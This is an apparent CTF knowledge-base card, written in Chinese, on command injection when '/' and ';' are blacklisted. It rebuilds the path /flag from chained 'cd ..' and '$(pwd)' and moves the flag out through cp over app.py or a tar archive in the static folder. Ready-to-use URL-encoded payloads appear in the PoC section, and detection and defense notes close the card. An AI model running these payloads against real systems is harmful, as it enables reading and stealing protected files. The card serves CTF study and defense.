---
id: web-command-injection-cd-pwd-path-reconstruction-exfil
title: 字符集受限命令注入：禁用 `/` 与 `;` 时用 `cd ..` + `echo $(pwd)` 拼出 /flag，cp/tar 经可读文件外带
type: scenario
domain: web
path: web
technique: constrained-charset-cd-pwd-path-reconstruction-exfil
tags:
- web
- command-injection
- blacklist-bypass
- shell
- path-reconstruction
- exfiltration
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-12'
updated: '2026-12-13'
verification:
  verified_by: V1100
  verified_at: '2026-12-13T01:30:13+08:00'
  notes: 已对照原文受限字符集命令注入节核对；验证时发现原文echo$(pwd)flag写法缺少分隔符会被当作echo/flag执行失败，已修正卡片为echo%09$(pwd)flag并说明Tab分隔，其余cd pwd拼路径与cp/tar外带一致
url: /docs/web/web-command-injection-cd-pwd-path-reconstruction-exfil/
draft: false
kb_aliases:
- 无斜杠命令注入
- 无分号命令注入
- cd .. 链 + pwd 拼绝对路径
- pwd 拼接绝对路径
- cp flag 到源码
- tar 打包到静态目录
---

## 一句话结论

当命令注入点通过 shell 执行、但黑名单同时禁掉 `/`、`;`、数字、引号等字符时，仍可用 `&&` 代替 `;` 顺序执行、用多次 `cd ..` 相对导航回到根目录、用 `echo` 加 Tab 分隔的 `$(pwd)` 输出 `/` 再拼 `flag`，经 `$()` 命令替换构造出 `/flag` 绝对路径，最后用 `cp` 把 flag 复制到可读的源码文件（或用 `mkdir static` + `tar` 打包到静态目录）借应用自身的读取/静态路由外带。

## 原理

- **分隔符替代**：`;` 被禁时 `&&`（逻辑与）同样能按顺序执行多条命令；`%0A` 换行在部分环境也可作分隔。
- **路径重建**：`/` 被禁使得无法直接写 `/flag`，但 `cd ..` 是纯相对导航、不需要斜杠；从任意深度反复 `cd ..` 最终停在根目录 `/`（继续 `cd ..` 仍在 `/`，可多写几次确保到达）。
- **`pwd` + 命令替换拼路径**：到根目录后 `pwd` 输出 `/`；`echo` 与 `$(pwd)flag` 之间必须用 Tab（URL 编码 `%09`）分隔，写成 `echo<Tab>$(pwd)flag`：`$(pwd)flag` 展开为单个词 `/flag`，`echo` 输出 `/flag`。若省略 Tab 写成 `echo$(pwd)flag`，整词会变成 `echo/flag` 被当作命令名执行而失败。再把整个 `$(cd ..&&…&&echo<Tab>$(pwd)flag)` 作为 `cp` 的源参数，即等价于 `cp /flag 目标文件`。该构造只用字母、`$`、括号、`&`、点与 Tab，不含 `/`、`;`、数字。
- **外带通道**：命令执行无回显时，把 flag 复制到应用本身可读取的文件（如覆盖当前源码 `app.py`，再访问 `/source` 路由读回）——注意目标可写且随后会被读取；或用 `tar czf static/flag.tar.gz /flag` 打包到静态目录，通过静态路由下载。
- **空白字符**：空格被过滤时用 `%09`（Tab）分隔参数，shell 正常接受。

## 触发条件

- 命令经 shell（如 `os.popen`、`system`、`Runtime.exec` 走 shell）执行，用户输入可进入命令串；
- 黑名单过滤了 `/`、`;` 等字符，但未禁止 `&&`、`$()`、字母或 `.`；
- 进程对 flag 及目标写入文件/静态目录有权限；
- 应用存在可读取目标文件的路由（源码回显、静态资源、下载接口）或可外连通道；
- 目标目录可访问根目录（容器内常见，工作目录深度有限）。

## 利用步骤

1. 确认注入点执行 shell 且无回显；统计黑名单字符（如 `/ ; 数字 引号 | 空格`）。
2. 构造 `cd ..` 链：数量多于当前工作目录深度，确保到达 `/`。
3. 用 `echo%09$(pwd)flag` 拼出 `/flag`（`%09` 解码为 Tab，用于分隔命令与参数），整体包在 `$()` 中作为源路径。
4. 选择落点：`cp $(cd ..&&…) app.py` 覆盖源码后访问 `/source` 读取；或 `mkdir static` 后用 `tar czf static$(cd..&&…)flag.tar.gz $(cd..&&…)flag` 生成静态压缩包并下载。
5. 将空格替换为 `%09`、`&` 替换为 `%26` 等 URL 编码后提交，读取外带结果。

## PoC

法一：复制 flag 覆盖可读源码文件（原文 payload，Tab/URL 编码示意）：

```text
cp%09$(cd%09..%26%26cd%09..%26%26cd%09..%26%26cd%09..%26%26cd%09..%26%26cd%09..%26%26cd%09..%26%26cd%09..%26%26echo%09$(pwd)flag)%09app.py
```

解码后等价于：

```bash
cp $(cd ..&&cd ..&&cd ..&&cd ..&&cd ..&&cd ..&&cd ..&&cd ..&&echo	$(pwd)flag) app.py
# echo 与 $(pwd) 之间为 Tab（即 %09），展开后等价于 cp /flag app.py，随后访问源码路由读取
```

法二：打包到静态目录后下载：

```bash
mkdir static
tar czf static$(cd ..&&cd ..&&cd ..&&pwd)flag.tar.gz $(cd ..&&cd ..&&cd ..&&pwd)flag
# 等价 tar czf static/flag.tar.gz /flag，访问 /static/flag.tar.gz 下载
```

PoC 未在本机执行。

## 变体与关联

- **斜杠替代**：`${HOME:0:1}`、`$(pwd)`、`tr` 生成 `/`；见 [[web-php-rce-command-injection-space-slash-filter-bypass]]。
- **落盘替代**：`|tee` 代替 `>`、相对路径取 flag；见 [[web-php-rce-blacklist-no-slash-no-redirect-tee-write-webshell]]。
- **无回显外带**：复制到源码/静态目录、压缩打包、写入可下载文件；结合应用自身路由最稳。
- **边界**：若命令不经 shell（参数数组直调）、或黑名单包含 `$`、`(`、`)`、`&`、`.`、字母，或进程无根目录访问权限，则需另找构造。

## 检测与防御

- **代码层**：不要用 shell 执行拼接命令；使用参数化 API（execve 数组）并以白名单校验参数；对 `$ ( ) & .` 等 shell 元字符统一拒绝。
- **运行时**：以最小权限用户运行，限制可读文件与可写目录；flag/密钥文件权限最小化；禁用不必要的 `cp/tar/pwd` 组合场景。
- **监控**：命令参数中出现 `%09`/Tab、`&&`、`$(`、连续 `cd ..`；进程创建 `tar/cp` 且源为敏感路径；静态目录出现异常压缩包。
